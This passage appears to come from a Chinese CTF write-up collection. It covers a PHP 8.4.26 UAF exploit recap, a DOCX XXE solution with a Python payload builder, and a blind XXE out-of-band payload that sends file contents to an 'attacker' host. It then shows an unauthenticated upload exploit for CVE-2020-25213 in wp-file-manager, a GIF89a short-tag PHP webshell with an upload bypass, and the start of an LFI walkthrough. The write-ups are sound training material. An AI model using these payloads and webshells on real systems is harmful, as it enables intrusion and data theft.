drwxr-xr-x    1 root root 4096 Nov 13 10:10 app
...
```

#### 4.读 flag：`/flag` 居然不存在

第一条命令自然是：

```sh
echo PWNED; id; ls -la /; cat /flag* /flag /flag.txt 2>/dev/null
```

结果 `ls /` 里没有 `/flag`，`cat` 也没输出。换成：

```sh
ls -la /app; env; cat /app/flag* 2>/dev/null
```

```text
FIND
total 32
drwxr-xr-x ... api
-rwxr-xr-x ... index.php
-rwxr-xr-x ... style.css
drwxr-xr-x ... uploads

PHP_VERSION=8.4.26
PHP_CLI_SERVER_WORKERS=4
...
FLAG=SYC{f2b620ee-d2a7-4685-b4ac-1efbbed15b5b}
```

<font color="red">Flag 在环境变量 `FLAG` 里。拿到 shell 的第一轮命令应该固定成 `id; ls -la /; env; find / -maxdepth 3 -name '*flag*' 2>/dev/null`，不要只盯 `/flag`。</font>

---

### 8.踩坑

| # | 坑 | 现象 | 怎么绕 |
|---|---|---|---|
| 1 | 以为是 SQL 注入 / LFI | `101'`、`UNION`、`../../etc/passwd`、`php://filter` 全返回 `item_not_found` | `id` 是严格匹配的字典键，趁早放弃 |
| 2 | 想用 PHP 内置服务器的源码泄露（Bug #71559） | 两个请求 pipelining，想把 `.php` 当静态文件读源码，返回的还是正常 JSON | 7.4.22 已修，8.4.26 打不动 |
| 3 | 域名过滤 | `Host` 不对时返回中文“域名未备案”404 | 请求必须带正确 `Host`，否则连不上题 |
| 4 | 照抄公开 exp 的 8 个 consumer | 第 2 个 consumer 起返回 404 / 32 字节普通 cookie，脚本直接退出 | 改成「至少 1 个 consumer 给出合法候选」，只发 1 个 |
| 5 | 找 `X-Powered-By: PHP/8.4.26` | 目标 `expose_php=Off`，没有版本头 | 用 preview 探针 + code leak 低 21 位指纹确认版本 |
| 6 | carrier delta 硬编码 66 | 换实例后 N=64/65 才命中，有时 66 | 扫描 `66, 64, 65, 63, 67, 62, 68`，命中即停 |
| 7 | 一连串错误 delta 把实例打挂 | 健康检查返回 502「题目实例暂时不可用」，重启后 ASLR 变了 | fresh 实例上先 leak、立刻用对 delta 打，别拿旧地址硬试 |
| 8 | 只找 `/flag` | `ls /` 没有，`cat /flag*` 空 | flag 在 `env` 里 |

<font color="red">这题最贵的经验是第 7 条：**地址是有寿命的。** 实例一重启，之前 leak 的 heap_base 全作废，必须重来。</font>

---

### 9.知识点小结

| 考点 | 要点 |
|---|---|
| 信息泄露的价值 | 一个“只回显版本 + worker”的调试接口，直接决定了整题的解法 |
| 版本比对 | 8.4.26 = php2shell 最后受影响版；8.4.27 修复 |
| RINIT 之前 | `session.upload_progress` 让 multipart 与 session 在业务代码前被处理 |
| OOM | `zend_bailout()` 用 `longjmp` 跳出，跳过清理 → 悬挂指针 |
| 持久 worker | `php -S` 的 worker 不死，UAF 才能跨请求利用 |
| 两次 leak | `Set-Cookie` 长度被改写 → 越界读堆（256 字节）/ 读代码指针（16 字节） |
| 地址计算 | `zif_system = zval_ptr_dtor - 0x204BC0`，低 21 位指纹校验构建 |
| 劫持点 | 伪造 HashTable 改 `pDestructor`，在 shutdown 遍历时执行 |
| 回显 | `/proc/net/tcp` 找 ESTABLISHED inode → `/proc/self/fd` 找 socket → 重定向 |
| 拿 flag | 先 `env`，flag 不一定在 `/flag` |

**一句话总结**：<font color="red">这题表面是“草稿泄露”，实际是**用一个调试接口把版本号骗出来，然后照着版本号打内核**——页面上的洞只是让你知道该翻哪一页 CVE。</font>

```text
SYC{f2b620ee-d2a7-4685-b4ac-1efbbed15b5b}
```

---

## 六.hyw工业 DOCX 元数据 XXE

### 1.题目信息与思路

| 项 | 内容 |
|---|---|
| 题目 | hyw工业 - 人才招聘系统 V2 / 简历极速索引系统 |
| 类型 | Web / Flask-Werkzeug / DOCX 元数据 / XXE（CWE-611） |
| 入口 | 简历上传表单，字段名 `file`，只收 `.docx` |
| 结果 | 读取 `/flag`，flag 直接回显在“作者”位置 |
| Flag | `SYC{f08e4d41-2fb5-4f8f-bd86-fb27936d4db3}` |

**一句话思路**：公告说“V2 只读简历的**元数据**、不读全文”，而元数据 `docProps/core.xml` **本身就是一个 XML**——只要解析器没关外部实体，改一个 `<dc:creator>` 就能让服务端把 `/flag` 当作者名念给你听。

---

### 2.首页公告

```bash
curl -i 'http://.../'
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/2.3.6 Python/3.9.25
```

```html
<title>hyw工业 - 人才招聘系统 V2</title>
<h1>hyw工业 - 简历极速索引系统</h1>
```

公告原文：

> HR 部门 V2 更新公告：
> 之前提取全文太慢了！为了进一步提升效率，我们重新编写了架构。现在系统**只会读取您简历文档的“元数据”**来进行快速建档。请确保您的 `.docx` 简历属性填写正确。

上传表单：

```html
<form class="upload-form" method="post" enctype="multipart/form-data">
  <input type="file" id="file-upload" name="file" accept=".docx">
  <input type="submit" value="提取元数据">
</form>
```

![首页与 V2 公告](./images/weekly/image-65.png)

<font color="red">公告里“只读元数据”这五个字不是功能说明，是提示。它等于告诉你：正文不用管，去盯 `docProps/core.xml`。</font>

---

### 3.正常上传看回显

用 `python-docx` 造一份正常简历，作者写 `Alice`：

```python
from docx import Document
d = Document()
d.add_paragraph("hello resume")
d.core_properties.author = "Alice"
d.core_properties.title = "Test Title"
d.core_properties.subject = "Test Subject"
d.core_properties.comments = "Test Comments"
d.save("test.docx")
```

上传：

```bash
curl -F "file=@test.docx;type=application/vnd.openxmlformats-officedocument.wordprocessingml.document" \
  'http://.../'
```

```html
<div class="result-box">成功提取简历作者信息：Alice</div>
```

![正常上传，作者被回显](./images/weekly/image-66.png)

这一步确认了三件事：

1. 服务端确实解析 DOCX，并且读的是 **core properties**；
2. 只取 **author / creator** 一个字段；
3. **返回值直接拼进 HTML**，没有过滤。

<font color="red">第 3 条是关键：有回显 = 不需要盲打，XXE 能直接读出来。</font>

> **名词：core properties（文档属性）** —— Word 里“文件 → 信息”那一栏：标题、作者、主题、备注、修订号。它们在 docx 包里是单独一个 XML。

---

### 4.docx 的结构

DOCX / OOXML 就是个 ZIP 包。一个最小 docx：

| 条目 | 作用 |
|---|---|
| `[Content_Types].xml` | 声明每种部件的类型 |
| `_rels/.rels` | 包级关系，指向主文档 |
| `word/document.xml` | 正文 |
| `docProps/core.xml` | **元数据（作者、标题、主题、备注）** |
| `docProps/app.xml` | 应用程序信息（公司、管理器等） |

`docProps/core.xml` 长这样：

```xml
<?xml version='1.0' encoding='UTF-8' standalone='yes'?>
<cp:coreProperties
    xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties"
    xmlns:dc="http://purl.org/dc/elements/1.1/"
    xmlns:dcterms="http://purl.org/dc/terms/"
    xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <dc:title>Test Title</dc:title>
  <dc:subject>Test Subject</dc:subject>
  <dc:creator>Alice</dc:creator>
  <dc:description>Test Comments</dc:description>
</cp:coreProperties>
```

页面上的“简历作者”就是 `<dc:creator>`。服务端读 `core_properties.author` 时，**必然要解析这个 XML**——这就是注入点。

> **名词：OOXML** —— Office 从 2007 起的格式标准，本质是「ZIP + 一堆 XML」。所以 docx/xlsx/pptx 里的任何 XML 部件，只要能塞进去，就有机会被解析。

---

### 5.XXE 原理

XML 允许在 DTD 里声明实体：

```xml
<!DOCTYPE cp:coreProperties [
  <!ENTITY xxe SYSTEM "file:///flag">
]>
```

然后在文档里引用：

```xml
<dc:creator>&xxe;</dc:creator>
```

如果解析器允许外部实体，`&xxe;` 会被替换成 `/flag` 的内容：

```text
① 解析 DTD，读到 <!ENTITY xxe SYSTEM "file:///flag">
② 展开 &xxe;，去读 file:///flag
③ 读到的字节填进 <dc:creator>
④ 服务端取 author → 拿到 flag 字符串
⑤ 页面把作者名原样回显
```

打不通的情况：解析器设了 `resolve_entities=False`、禁了 DTD，或者用了 `defusedxml`。这题显然没有。

> **名词：DTD** —— 文档类型定义，XML 开头那段 `<!DOCTYPE ...>`，用来声明元素和实体。**外部实体就是在 DTD 里声明“去读一个外部资源”的实体。**
>
> **名词：XXE / CWE-611** —— XML External Entity，XML 外部实体注入；CWE-611 是它的官方编号（Improper Restriction of XML External Entity Reference）。

---

### 6.造恶意 docx

核心思路：拿正常 `test.docx` 当模板，**只替换 `docProps/core.xml`**，其他 ZIP 条目原封不动。这样它仍是一个合法 OOXML 包，服务端能正常打开，只是在解析 core.xml 时触发实体。

```python
import zipfile

src = "test.docx"
dst = "xxe_flag.docx"
uri = "file:///flag"

core = f'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE cp:coreProperties [
  <!ENTITY xxe SYSTEM "{uri}">
]>
<cp:coreProperties
  xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties"
  xmlns:dc="http://purl.org/dc/elements/1.1/">
  <dc:title>XXE</dc:title>
  <dc:creator>&xxe;</dc:creator>
  <dc:description>XXE</dc:description>
  <cp:revision>1</cp:revision>
</cp:coreProperties>'''.encode()

with zipfile.ZipFile(src) as zin, zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as zout:
    for item in zin.infolist():
        data = core if item.filename == "docProps/core.xml" else zin.read(item.filename)
        zout.writestr(item, data)
```

四个要点：

| 要点 | 说明 |
|---|---|
| `<!DOCTYPE ...>` 位置 | 必须在根元素 `<cp:coreProperties>` **之前** |
| 实体名 | `xxe` 随便叫，但要和引用处一致 |
| `SYSTEM "file:///flag"` | 本地文件读取；换成 `http://` 就是 SSRF |
| 引用点 | 必须是 `<dc:creator>&xxe;</dc:creator>`，因为服务端只取 author |

![docProps/core.xml 注入外部实体](./images/weekly/image-67.png)

---

### 7.上传拿 flag

```bash
curl -F "file=@xxe_flag.docx;type=application/vnd.openxmlformats-officedocument.wordprocessingml.document" \
  'http://.../'
```

```html
<div class="result-box">成功提取简历作者信息：SYC{f08e4d41-2fb5-4f8f-bd86-fb27936d4db3}</div>
```

![上传后直接回显 flag](./images/weekly/image-68.png)

<font color="red">这道题不用盲打 OOB：元数据解析结果被原样反射，所以我们读什么、页面就回显什么。</font>

---

### 8.读 passwd 验证

把 `uri` 换成 `file:///etc/passwd`，同样能读：

```text
成功提取简历作者信息：root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...
```

<font color="red">这一步是“确认漏洞性质”：不是 `/flag` 被特判，而是**通用的 XML 外部实体文件读取**。</font>

flag 路径未知时的探测顺序：

| 文件 | 能拿到什么 |
|---|---|
| `/etc/passwd` | 用户与 shell，确认能读 |
| `/proc/self/environ` | 进程环境变量，**很多题的 FLAG 就在这** |
| `/proc/self/cmdline` | 启动命令，看工作目录和入口 |
| `/app/*`、`/flag`、`/flag.txt` | 常见 flag 位置 |

---

### 9.为什么只读元数据更危险

开发者常见的错觉是：

> 我只读元数据、不读正文，应该很安全。

但元数据本身就是 XML：

```text
docx (ZIP)
  └─ docProps/core.xml (XML)
       └─ <dc:creator> ... </dc:creator>
```

**只要解析 XML，就要面对 XXE。** “只读元数据”只是缩小了业务范围，没有改变「不可信 XML 进入解析器」这个事实。反而因为元数据解析通常交给通用 OOXML 库，最容易被忽略。

完整链路：

```text
用户上传 .docx
  → 服务端解 ZIP
  → 解析 docProps/core.xml
  → XML 解析器展开外部实体
  → 读取 file:///flag
  → 取 dc:creator
  → 拼进 HTML 返回
```

根因两条：

1. **XML 解析器允许外部实体 / DTD**（CWE-611）；
2. **不可信输入（上传文件）直接进 XML 解析**，而且解析结果被反射。

---

### 10.盲 XXE 与其他打法

这题回显，所以没走盲打。但同一种洞在不回显时也能打成，思路记一下：

**盲 XXE / OOB**（把内容带外发到自己的服务器）：

```xml
<!ENTITY % file SYSTEM "file:///flag">
<!ENTITY % dtd SYSTEM "http://attacker/evil.dtd">
%dtd;
```

`evil.dtd`：

```xml
<!ENTITY % all "<!ENTITY send SYSTEM 'http://attacker/?x=%file;'>">
%all;
```

再在 `dc:creator` 里引用 `&send;`。

> **名词：OOB（Out-of-Band）** —— 不回显时，让目标主动向攻击者发起请求，把数据藏在 URL 里带出来。

其他利用方向：

| 方向 | 做法 | 用途 |
|---|---|---|
| SSRF | 把 `file:///flag` 换成 `http://127.0.0.1:5000/...` 或内网地址 | 探内网、云元数据 |
| 拒绝服务 | Billion Laughs 实体递归膨胀 | 耗尽内存（CTF 不这么打，真实环境是风险） |
| 换解析点 | `docProps/app.xml` 的 `Company`/`Manager`、`customXml/item1.xml`、`_rels/.rels` | 作者字段不可控时换入口 |

---



### 11.XXE 知识点小结

| 考点 | 要点 |
|---|---|
| 公告读法 | “只读元数据”= 去盯 `docProps/core.xml` |
| DOCX 结构 | ZIP + XML，元数据单独一个部件 |
| 回显点 | 服务端取 `author` → 页面原样输出，等于自带数据出口 |
| XXE 构造 | `DOCTYPE` 声明实体 + `&xxe;` 引用；`DOCTYPE` 必须在根元素前 |
| 打包细节 | 只换 `core.xml`，其余条目原样保留，包才合法 |
| 性质确认 | 能读 `/etc/passwd` → 通用文件读取，不是 `/flag` 特判 |
| 不回显时 | 盲 XXE / OOB：参数实体 + 外部 DTD 把内容带出 |
| 根因 | CWE-611：允许外部实体；不可信 XML 进解析器且结果被反射 |

**一句话总结**：<font color="red">它不是“文件上传漏洞”，是**“上传的文件里有一段 XML，而那段 XML 被一个没设防的解析器读了”**——只改一个作者字段，flag 就从“作者名”里出来了。</font>

```text
SYC{f08e4d41-2fb5-4f8f-bd86-fb27936d4db3}
```

## agent搭建训练本地与线上
![alt text](image-100.png)
#### 1.本次续加训练不仅加了图形化，还加了本地模型的自我学习提升能力，让qwen3+coder能够在他自己或我解新题成功时能够保存其解题思路，而且还补充了30几种题型tools调用链路，还加了100多道高质量训练具有唯一真实轨迹题
#### 2.deepseek chat也能熟练调用本机工具，不过因为我现在的本机agent的思维方式不够我还没将其接上，现在是chat执行+resoner规划
#### 3.后面几天将高质量题补充到486{也就是8g显卡目前的理论极限}
#### 4.加题的过程本质就是在训练ai调用工具的能力和独立完成长链条新题的能力


---
# WEEK6

## 七.2025新春挑战赛-入侵分析（Web-插件漏洞 CVE-2020-25213）

> 题目类型：**Web - WordPress 插件漏洞（CVE 复现）＋ 目录扫描 / OSINT**
> 平台：CTF+（2025新春挑战赛）
> 容器：`http://80-a98c8417-2ebb-4b7f-a62f-afcdfdb753e9.challenge.ctfplus.cn`
> Flag 格式：`flag{CVE编号_插件名}`（hint1：插件名全小写；hint2：去掉版本号）

### 1.这题的 flag 不是"读"出来的

题面给的是场景：一位科幻作者的 WordPress 博客被植入 webshell、后台登不上，凶手用的是**某个 WordPress 插件漏洞**，要求你复现攻击过程与入侵路径。

注意 flag 格式 `flag{CVE编号_插件名}` —— <font color="red">答案不是容器里的某个文件，而是"攻击者用的是哪个 CVE、打的哪个插件"</font>。所以这题本质是**指纹识别 + 漏洞归因**，先认站点、再认插件、最后把版本对到 CVE 编号上。

### 2.信息收集：先认出这是 WordPress

访问首页，页面标题是「喵喵的小窝」，HTML 里出现三处特征：

```text
/wp-content/themes/twentytwentyfive/style.css?ver=1.0
/xmlrpc.php?rsd
/index.php?rest_route=/
```

`wp-content`、`xmlrpc.php`、`rest_route` 这三个词只要出现一个就基本能定性 WordPress，这里是三个全中。顺手看 `/?rest_route=/`，返回：

```json
{"name":"喵喵的小窝","namespaces":["oembed/1.0","wp/v2","wp-site-health/v1","wp-block-editor/v1"],...}
```

只有核心命名空间、没有任何插件注册的 REST 路由 —— 说明插件没在这个接口上暴露自己，得换别的路子找插件。

### 3.目录扫描：把插件目录和 readme 翻出来

WordPress 的插件固定放在 `/wp-content/plugins/<插件名>/`，而 WordPress.org 分发的插件一定带一个 `readme.txt`，里面写着 `Stable tag`（当前版本号）。<font color="red">这就等于"不用登录也能读到插件版本"的标准入口</font>。

直接打：

```http
GET /wp-content/plugins/wp-file-manager/readme.txt HTTP/1.1
Host: 80-a98c8417-2ebb-4b7f-a62f-afcdfdb753e9.challenge.ctfplus.cn
```

响应开头就是版本信息：

```text
=== File Manager ===
Contributors: mndpsingh287
Tags: wp-file-manager, elfinder, file manager, ...
Requires at least: 4.0
Tested up to: 5.4.1
Requires PHP: 5.2.4
Stable tag: 6.0
License: GPLv2 or later
```

![alt text](./images/weekly/image-102.png)

`Stable tag: 6.0` —— 装的是 **File Manager 6.0**，插件目录名 `wp-file-manager`，也就是大家常说的 WP File Manager。

### 4.版本对上 CVE

wp-file-manager 的任意文件上传漏洞是 **CVE-2020-25213**，影响 **< 6.9**（6.9 版本才修）。这里 6.0 明显在受影响区间里。

漏洞成因说白了就一句：<font color="red">插件把 elFinder 的 PHP 连接器 `lib/php/connector.minimal.php` 直接丢在 web 目录里，既没做登录校验、也没做 nonce 校验，而 elFinder 的 `upload` 命令又允许上传任意后缀（包括 `.php`）</font>。于是任何人往这个 connector POST 一个文件，文件就落在 `lib/files/` 下，并且被 PHP 正常解析。

### 5.确认入口真的没设防

```http
GET /wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php HTTP/1.1
```

响应正文只有 27 字节：

```json
{"error":["errUnknownCmd"]}
```

![alt text](./images/weekly/image-103.png)

这是 elFinder 的标准应答格式 —— 它连"你没给 cmd 参数"这种话都愿意回，说明**请求已经进到 elFinder 的处理逻辑里了**，没有 403、没有跳登录。正常做过鉴权的站点，这里应该是 403 或直接跳 `wp-login.php`。

### 6.手动构造上传（Burp 或 curl，不写脚本）

elFinder 的 `upload` 命令要这几个 multipart 字段：

| 字段 | 值 | 含义 |
|---|---|---|
| `reqid` | `17457a1fe6959` | 请求编号，随便给一个即可 |
| `cmd` | `upload` | 要执行的命令：上传 |
| `target` | `l1_Lw` | 目标目录的 hash。`l1_` 是卷 id，`Lw` 是 base64 的 `/`，合起来就是"根目录" |
| `mtime[]` | `1576045135` | 文件时间戳，给个数字就行 |
| `upload[]` | 文件本体 | 真正上传的内容 |

先准备一个只回显的测试马（不要放真后门，验证通了就够）：

```php
<?php echo "wpfm-poc-ok-".(7*7); ?>
```

Burp Repeater 里发原始报文（boundary 随便定，前后要一致）：

```http
POST /wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php HTTP/1.1
Host: 80-a98c8417-2ebb-4b7f-a62f-afcdfdb753e9.challenge.ctfplus.cn
Content-Type: multipart/form-data; boundary=----wpfm
Content-Length: <自动>

------wpfm
Content-Disposition: form-data; name="reqid"

17457a1fe6959
------wpfm
Content-Disposition: form-data; name="cmd"

upload
------wpfm
Content-Disposition: form-data; name="target"

l1_Lw
------wpfm
Content-Disposition: form-data; name="mtime[]"

1576045135
------wpfm
Content-Disposition: form-data; name="upload[]"; filename="poc.php"
Content-Type: image/png

<?php echo "wpfm-poc-ok-".(7*7); ?>
------wpfm--
```

命令行等价的写法（字段一一对应，`filename` 故意带 `.php`，`type` 假装成图片）：

```bash
curl -s -X POST "$BASE/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php" \
  -F "reqid=17457a1fe6959" -F "cmd=upload" -F "target=l1_Lw" \
  -F "mtime[]=1576045135" -F "upload[]=@poc.php;type=image/png"
```

返回的 JSON 直接告诉你文件落在哪：

```json
{"added":[{"mime":"text/x-php","size":"35","name":"poc.php",
"url":"\/wp-content\/plugins\/wp-file-manager\/lib\/php\/..\/files\/poc.php"}],...}
```

<font color="red">这里有个坑：`url` 里写的是 `lib/php/../files/`，浏览器不会帮你解 `..`，要自己算成 `lib/files/`</font>：

```text
/wp-content/plugins/wp-file-manager/lib/php/   ← connector 所在目录
/wp-content/plugins/wp-file-manager/lib/files/ ← upload 的落地目录（php 的上一级/../files）
```

访问落地文件：

```text
http://80-a98c8417-2ebb-4b7f-a62f-afcdfdb753e9.challenge.ctfplus.cn/wp-content/plugins/wp-file-manager/lib/files/poc.php
```

页面回显 `wpfm-poc-ok-49` —— 上传的 PHP 被服务器执行了，RCE 成立。

![alt text](./images/weekly/image-104.png)

（官方讨论区的做法是把这个马换成一句话 `<?php eval($_POST['cmd']); ?>`，再用蚁剑连上去看目录、找 webshell 痕迹；那是"复现入侵路径"的后渗透部分，对拿 flag 不是必需的。）

### 7.入侵路径还原：容器里留下的痕迹

题面还要求"复现入侵路径"。这个容器的 Apache 开着目录索引（autoindex），所以攻击者留下的东西基本是摊在明面上的，直接翻目录就能看到：

```text
/wp-content/uploads/2025/01/                     wp-file-manager.6.0.zip      ← 6.0 版插件的安装包
/wp-content/plugins/wp-file-manager/lib/files/   config.php   phpinfo.php      ← phpinfo 探针，落在 connector 的上传目录里
/wp-content/uploads/wp-file-manager-pro/fm_backup/            (空目录)        ← 插件自带的备份目录
```

把它们串起来，就是一条完整的入侵链：

1. **装插件**：`uploads/2025/01/wp-file-manager.6.0.zip` 说明这台博客装的是 6.0 版安装包 —— 版本就此定死。
2. **探活**：攻击者先用 `connector.minimal.php` 的 upload 命令传了一个 `phpinfo.php` 到 `lib/files/`，确认"能写 php、能被解析"。（这个文件现在还躺在目录里，就是你复现时最好的物证。）
3. **落马**：确认可解析后，把探针换成一个能执行命令的马，用蚁剑连上去改后台密码、往主题/文章里插内容 —— 对应题面"被植入 webshell、后台登不上"。
4. **归因**：入口只有一个，`wp-file-manager 6.0` 的未授权上传，即 **CVE-2020-25213**。

先看安装包留下的版本证据：

![alt text](./images/weekly/image-106.png)

`uploads/2025/01/wp-file-manager.6.0.zip`，3.5M —— 站点装的就是这个 6.0 版。

再看 connector 的上传目录：

![alt text](./images/weekly/image-105.png)

`lib/files` 里只有两个文件：`config.php` 是插件自带的配置，`phpinfo.php` 只有 **22 字节**（内容就一句 phpinfo），却能被正常执行、吐出 88KB 的 PHP 信息页 —— 这就是攻击者落地 webshell 前先用的探针。

<font color="red">所以这题的"入侵路径"不是猜的：`uploads` 里的 zip 定版本，`lib/files` 里的 phpinfo 定入口，两者指向同一个插件。</font>

### 8.把 flag 拼出来

- hint1 插件名全小写 → `wp-file-manager`
- hint2 去掉版本号 → 只留 `CVE-2020-25213`
- 格式 `flag{CVE编号_插件名}` → 中间用下划线连接

<font color="red">**提交值：flag{CVE-2020-25213_wp-file-manager}**</font>

### 9.知识点小结

| 考点 | 要点 |
|---|---|
| 站点指纹 | `wp-content` / `xmlrpc.php` / `rest_route` 三选一即可定性 WordPress |
| 插件枚举 | 插件必在 `/wp-content/plugins/<名>/`，`readme.txt` 的 `Stable tag` 就是版本 |
| 版本→CVE | wp-file-manager < 6.9 = CVE-2020-25213（未授权上传） |
| 未授权判定 | connector 回 `{"error":["errUnknownCmd"]}` 而不是 403 = 裸奔 |
| 关键参数 | `cmd=upload`+`target=l1_Lw`（`Lw`=base64("/")）+`upload[]` |
| 路径陷阱 | 返回的 `url` 带 `../`，真实落地目录是 `lib/files/` |
| 题型本质 | flag 是"CVE 编号 + 插件名"，考的是归因不是提权 |

### 10.名词解释

- **elFinder**：一个开源的 web 文件管理器（类似网页版资源管理器），本身不带鉴权，靠调用方自己做权限。
- **connector**：elFinder 的服务端入口文件，前端所有文件操作都 POST 到它这里。
- **CVE**：公共漏洞编号（Common Vulnerabilities and Exposures），一个编号对应一个已公开的漏洞。
- **multipart/form-data**：带文件上传的表单编码，用 boundary 分隔每个字段。
- **指纹识别**：根据页面特征（路径、header、报错）判断对方用了什么框架/插件。

**一句话总结**：<font color="red">这题根本没让你打进去，是让你"认出来"——首页三个 WordPress 特征认出框架，`readme.txt` 的 `Stable tag: 6.0` 认出插件版本，再把 6.0 对到 CVE-2020-25213，flag 就是 `flag{CVE-2020-25213_wp-file-manager}`；顺手 POST 一次 connector 只是为了证明这个 CVE 在这个容器上确实成立。</font>

---
## 八.极客大挑战 2023 web-n00b_Upload（Web-文件上传 RCE）

### 1.题目与思路

| 项 | 内容 |
|---|---|
| 题目 | 极客大挑战 2023 · web-n00b_Upload |
| 类型 | Web / 文件上传（后缀 + 文件头 + 内容三重校验） |
| 入口 | `POST /upload_file.php`，文件字段名 `file` |
| 结果 | 传上 PHP 短标签马，`www-data` 权限执行命令 |
| Flag | `GEEK{a86803cb-bd59-4da3-9545-9aa3b6ccb8bb}` |

**一句话思路**：这题摆了三道关（后缀、文件头、内容），但每一关都只做了"表面功夫"，三个洞拼起来就是一个 `GIF89a` 开头的短标签马。

---

### 2.先摸接口

首页就一个上传表单：

```html
<form action="upload_file.php" method="post" enctype="multipart/form-data">
  <input type="file" name="file" id="file">
  <input type="submit" name="submit" value="提交">
</form>
<!-- Apache/2.4.10 (Debian) -->
```

`enctype="multipart/form-data"` 说明文件是走 multipart 分段传的，文件名、类型、内容各自是独立字段 —— <font color="red">后面能"骗过校验"，靠的就是这几个字段可以被分别伪造。</font>

---

### 3.把报错当"说明书"，逐关试探

#### 1.先直传 `shell.php`

```text
你传的什么文件？
```

#### 2.换后缀：`.php5` / `.phtml` / `.pht`

```text
你传的什么文件？
```

说明第一关是**后缀白名单**，`.php` 系全部拒。

#### 3.传一张正经 jpg（文件名 `shell.jpg`）

```text
后缀过了
头部过了
你上传的内容一看就是木马
```

<font color="red">三句回显正好对应三关：后缀过了（第 1 关）、头部过了（第 2 关）、内容被拦（第 3 关）。题目把检测顺序都告诉你了，等于给了施工图。</font>

---

### 4.第一关 + 第三关：GIF89a 文件头 + `<?=` 短标签

#### 1.文件头

第二关查的是文件头（magic bytes），GIF 的文件头是 ASCII 的 `GIF89a`，直接写在文件最前面就行：

```php
GIF89a<?=system($_GET["c"]);?>
```

#### 2.内容检测为什么拦不住 `<?=`

服务端的内容检测只匹配 `<?php` 这个字面串，而 `<?=` 是 **echo 短标签**：自 PHP 5.4 起恒可用，不依赖 `short_open_tag` 配置，等价于 `<?php echo ...; ?>`。

<font color="red">检测规则写的是"关键词黑名单"，而 PHP 的"开标签"有好几种写法（`<?php`、`<?=`、`<%` 历史遗留），黑名单只堵了一种，剩下的一种照样能执行。</font>

---

### 5.第二关：`filename` 参数偷换后缀

光有内容还不够，落盘必须是 `.php` 才会被解析。这里靠一个**同名不同源的参数**：

```text
multipart 里 file 段自己的 filename：shell.php
POST 里另带一个普通字段：filename=shell.jpg
```

服务端拿 `$_POST['filename']` 去做后缀白名单校验（看到 `.jpg` 放行），但真正落盘时用的是上传文件自己的名字（`$_FILES['file']['name']`，`.php`）。

<font color="red">校验用的值和最终使用的值来自两个不同来源，这就是"参数混淆"：你校验的是 A，我保存的是 B。上传题里这类洞比"后缀黑名单"还常见。</font>

---

### 6.完整请求（Burp Repeater 或 curl）

```bash
curl -s -i \
  -F "file=@shell.php;filename=shell.php;type=image/gif" \
  -F "filename=shell.jpg" \
  -F "submit=提交" \
  "http://<target>/upload_file.php"
```

响应关键三行 + 落地路径：

```text
后缀过了
头部过了
文件内容好像没问题
文件存储在: uploadtest/728511_6b0bba8693458.php
```

注意落盘名是 `728511_` 前缀 + 原文件名，<font color="red">前缀是服务端加的随机数，说明它做了"文件名随机化"，但没做"后缀白名单"，随机化挡不住解析。</font>

---

### 7.连马执行命令

```http
GET /uploadtest/728511_6b0bba8693458.php?c=id
```

```text
GIF89auid=82(www-data) gid=82(www-data)
```

`GIF89a` 被原样输出，是因为它在 `<?=` 之前、属于 HTML 文本，浏览器/终端都会照显。

接着找 flag：

```http
GET /uploadtest/728511_6b0bba8693458.php?c=ls -la /;cat /flag*
```

```text
-rw-r--r-- 1 root root 43 /flag
GEEK{a86803cb-bd59-4da3-9545-9aa3b6ccb8bb}
```

---

### 8.复盘要点

| 关卡 | 检测手段 | 绕过点 |
|---|---|---|
| 后缀 | 白名单 | `POST filename` 与 `$_FILES['name']` 不同源 |
| 文件头 | magic bytes | 前置 `GIF89a` |
| 内容 | `<?php` 关键词 | 换 `<?=` 短标签 |
| 落盘 | 随机前缀 | 只防重名，不防解析 |
| 解析 | Apache 按后缀交给 PHP | 后缀仍是 `.php` |

---

### 9.名词解释

- **multipart/form-data**：带文件上传的表单编码，`filename`、`Content-Type`、正文各自独立，都能被单独改写。
- **magic bytes（文件头）**：文件开头几个字节，用来判断真实类型，GIF 是 `GIF89a`。
- **短标签 `<?=`**：等价于 `<?php echo`，PHP 5.4 起始终可用。
- **参数混淆**：校验用的参数名和实际取值用的参数名不一致，攻击者分别喂不同值。

**一句话总结**：<font color="red">三关都是"看得见但没看仔细"：文件头加个 `GIF89a`、内容换成 `<?=`、后缀用 `filename` 参数偷换，最后落盘仍是 `.php`，一句话木马就活了。</font>

---

## 九.ctfshow web4（Web-文件包含 LFI）

### 1.题目与思路

| 项 | 内容 |
|---|---|
| 题目 | ctf.show · web4 |
| 类型 | Web / 文件包含（LFI，任意文件读取） |
| 入口 | `GET /?url=` |
| 结果 | 读系统文件定位 webroot，读 webroot 上一级拿 flag |
| Flag | `ctfshow{b8811611-4249-46d0-b7c0-d1c5fe49b36b}` |

**一句话思路**：源码就一行 `include($_GET['url'])`，没有任何过滤。那就把 `include` 当成"文件读取器"用：先读 `/etc/passwd` 证明能读，再读 nginx 配置找到网站根目录，最后去根目录的**上一级**拿 flag。

---

### 2.源码

```php
<?php include($_GET['url']); ?>
```

`include` 的两个特点决定了这题怎么打：

```text
1. 被包含的文件如果存在，就"读进来执行"
2. 文件不存在时只给 warning，页面继续往下走
```

所以 `.php` 文件会被当代码跑，`.txt`、`passwd` 这种非 PHP 文件会被**原样输出** —— 后者正是"任意文件读取"的来源。

---

### 3.确认 LFI

```http
GET /?url=/etc/passwd HTTP/1.1
```

```text
root:x:0:0:root:/root:/bin/ash
```

`/bin/ash` 说明容器是 Alpine。<font color="red">能读到 `/etc/passwd` 就等于拿到了"任意文件读取"的通行证，剩下的只是找文件。</font>

---

### 4.找 flag：先把常见路径过一遍

```text
/flag
/flag.txt
/tmp/flag.txt
/var/www/html/flag.php
```

`/tmp/flag.txt` 回了一个 `flag_here` —— 假的，干扰项。

---

### 5.读 nginx 配置定位 webroot

```http
